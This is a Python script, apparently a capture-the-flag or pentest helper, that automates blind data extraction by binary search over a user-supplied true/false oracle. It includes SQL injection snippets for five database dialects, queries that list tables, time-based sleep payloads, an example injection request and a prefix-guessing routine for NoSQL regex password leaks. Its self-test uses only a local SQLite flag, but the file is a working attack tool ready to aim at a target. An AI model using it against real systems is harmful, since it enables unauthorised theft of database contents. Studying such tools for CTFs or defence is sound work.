#!/usr/bin/env python3
"""Blind extraction by binary search. You write ONE function: oracle(condition) -> bool.

Works for boolean-based and time-based SQLi, NoSQL $regex, XPath, LDAP, SSTI booleans,
anything where you can ask "is this condition true?".

    python3 blind_extract.py            # runs the built-in self-test (in-memory SQLite)

Typical use: edit oracle() and QUERY at the bottom, then run.
"""
import sys
import time
from concurrent.futures import ThreadPoolExecutor

# ---------------------------------------------------------------- SQL dialect snippets
# {q} = subquery returning one string, {i} = 1-based position, {n} = number to compare
DIALECTS = {
    "mysql":    {"len": "CHAR_LENGTH(({q}))",      "chr": "ORD(SUBSTRING(({q}),{i},1))"},
    "postgres": {"len": "LENGTH(({q})::text)",     "chr": "ASCII(SUBSTRING(({q})::text,{i},1))"},
    "sqlite":   {"len": "LENGTH(({q}))",           "chr": "UNICODE(SUBSTR(({q}),{i},1))"},
    "mssql":    {"len": "LEN(({q}))",              "chr": "UNICODE(SUBSTRING(({q}),{i},1))"},
    "oracle":   {"len": "LENGTH(({q}))",           "chr": "ASCII(SUBSTR(({q}),{i},1))"},
}
# What to ask first:
#   mysql     SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()
#   postgres  SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public'
#   sqlite    SELECT group_concat(sql) FROM sqlite_master
#   mssql     SELECT STRING_AGG(name,',') FROM sys.tables
#   oracle    SELECT LISTAGG(table_name,',') WITHIN GROUP (ORDER BY 1) FROM user_tables


def bsearch(ask_gt, lo=0, hi=127):
    """Smallest v in [lo, hi] with not ask_gt(v). ask_gt(n) answers 'value > n ?'."""
    while lo < hi:
        mid = (lo + hi) // 2
        if ask_gt(mid):
            lo = mid + 1
        else:
            hi = mid
    return lo


def extract(oracle, query, dialect="mysql", max_len=4096, hi=127, workers=1, known=""):
    """Dump the string returned by `query`. oracle(cond_sql) -> bool."""
    d = DIALECTS[dialect]
    length = bsearch(lambda n: oracle(f"{d['len'].format(q=query)}>{n}"), 0, max_len)
    print(f"[*] length = {length}", file=sys.stderr)

    def char_at(i):
        expr = d["chr"].format(q=query, i=i)
        return chr(bsearch(lambda n: oracle(f"{expr}>{n}"), 0, hi))

    out = list(known)
    todo = range(len(known) + 1, length + 1)
    if workers > 1:
        with ThreadPoolExecutor(workers) as ex:
            for c in ex.map(char_at, todo):
                out.append(c)
                print("\r" + "".join(out), end="", file=sys.stderr, flush=True)
    else:
        for i in todo:
            out.append(char_at(i))
            print("\r" + "".join(out), end="", file=sys.stderr, flush=True)
    print(file=sys.stderr)
    return "".join(out)


def extract_by_prefix(test, alphabet=None, known="", max_len=200):
    """For oracles that can only test a prefix/regex (NoSQL $regex, LIKE, CSS, XS-leak).
    test(prefix) -> bool   e.g. {"password": {"$regex": "^" + re.escape(prefix)}}"""
    import string
    alphabet = alphabet or string.ascii_letters + string.digits + "_{}-!@#$%^&*()+=.,:;<>?/|~ "
    while len(known) < max_len:
        for c in alphabet:
            if test(known + c):
                known += c
                print("\r" + known, end="", file=sys.stderr, flush=True)
                break
        else:
            break
    print(file=sys.stderr)
    return known


def timed(send, delay=2.0, margin=0.6):
    """Turn a request sender into a boolean oracle for time-based injection.
    send(cond) must issue the request whose payload sleeps `delay` seconds when cond is true:
        mysql     IF(({cond}),SLEEP(2),0)
        postgres  (SELECT CASE WHEN ({cond}) THEN pg_sleep(2) ELSE pg_sleep(0) END)
        mssql     IF ({cond}) WAITFOR DELAY '0:0:2'
        sqlite    CASE WHEN ({cond}) THEN randomblob(300000000) ELSE 0 END
    """
    def oracle(cond):
        t = time.monotonic()
        send(cond)
        return time.monotonic() - t >= delay * margin
    return oracle


# ---------------------------------------------------------------- EDIT BELOW
def oracle(cond):
    """Return True when `cond` is true on the target. Example (boolean, GET param):

        import requests
        r = requests.get(URL, params={"id": f"1 AND ({cond})-- -"})
        return "Welcome" in r.text
    """
    raise NotImplementedError


def _selftest():
    import sqlite3
    db = sqlite3.connect(":memory:", check_same_thread=False)
    db.execute("CREATE TABLE flag(v)")
    db.execute("INSERT INTO flag VALUES ('CTF{bl1nd_but_n0t_l0st}')")
    calls = [0]

    def local_oracle(cond):
        calls[0] += 1
        return db.execute(f"SELECT 1 WHERE {cond}").fetchone() is not None

    got = extract(local_oracle, "SELECT v FROM flag", dialect="sqlite")
    assert got == "CTF{bl1nd_but_n0t_l0st}", got
    got2 = extract_by_prefix(lambda p: db.execute("SELECT 1 FROM flag WHERE v GLOB ?", (p.replace("[", "[[]") + "*",)).fetchone() is not None,
                             alphabet="CTF{}_abcdefghijklmnopqrstuvwxyz0123456789")
    assert got2 == "CTF{bl1nd_but_n0t_l0st}", got2
    print(f"self-test OK: {got}  ({calls[0]} requests for the binary search)")


if __name__ == "__main__":
    try:
        QUERY = "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"
        print(extract(oracle, QUERY, dialect="mysql"))
    except NotImplementedError:
        _selftest()
